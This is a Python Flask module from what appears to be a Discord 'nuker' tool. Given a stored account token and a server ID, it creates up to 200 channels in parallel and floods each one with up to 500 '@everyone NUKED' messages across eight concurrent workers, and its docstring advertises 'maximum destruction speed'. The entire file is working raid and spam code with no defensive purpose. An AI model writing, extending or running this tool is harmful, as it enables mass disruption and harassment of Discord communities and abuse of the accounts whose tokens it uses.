"""
ZGHAB module — create N channels then spam messages in all of them
Maximum destruction speed using 8 parallel threads
"""
import asyncio
import aiohttp
from flask import Blueprint, request, jsonify, session
from .base import DiscordClient

zghab_bp = Blueprint('zghab', __name__)


def _get_creds():
    return session.get('token'), session.get('guild_id')


async def _execute(
    token:       str,
    guild_id:    str,
    room_name:   str,
    rooms_count: int,
    message:     str,
    msg_count:   int,
):
    client  = DiscordClient(token)
    created = []

    # ── PHASE 1: Create channels in parallel ────────────────────────────
    items = list(range(rooms_count))

    async def create_ch(sess, i):
        name = f"{room_name}-{i+1}"
        status, data = await client.post(
            sess,
            f'/guilds/{guild_id}/channels',
            json={'name': name, 'type': 0}
        )
        if status in (200, 201):
            created.append(data)
        return status in (200, 201), name

    await client.parallel(items, create_ch, threads=8)

    # ── PHASE 2: Spam all channels in parallel ───────────────────────────
    total_sent = 0
    ch_idx     = 0
    lock       = asyncio.Lock()

    async def spam_worker(sess):
        nonlocal ch_idx, total_sent
        while True:
            async with lock:
                if ch_idx >= len(created):
                    return
                ch = created[ch_idx]
                ch_idx += 1

            for _ in range(msg_count):
                status, _ = await client.post(
                    sess,
                    f'/channels/{ch["id"]}/messages',
                    json={'content': message}
                )
                if status in (200, 201):
                    async with lock:
                        total_sent += 1

    async with aiohttp.ClientSession() as sess:
        await asyncio.gather(*[spam_worker(sess) for _ in range(8)])

    return {
        'ok':          True,
        'channels':    len(created),
        'msg_per_ch':  msg_count,
        'total_msgs':  total_sent,
    }


@zghab_bp.route('/execute', methods=['POST'])
def execute():
    token, guild_id = _get_creds()
    if not token:
        return jsonify({'ok': False, 'error': 'Not connected'}), 401

    data        = request.get_json() or {}
    room_name   = data.get('room_name',  '💀nuked💀')
    rooms_count = min(int(data.get('rooms_count', 30)), 200)
    message     = data.get('message',   '@everyone NUKED 💀')
    msg_count   = min(int(data.get('msg_count', 50)), 500)

    return jsonify(DiscordClient.run(
        _execute(token, guild_id, room_name, rooms_count, message, msg_count)
    ))
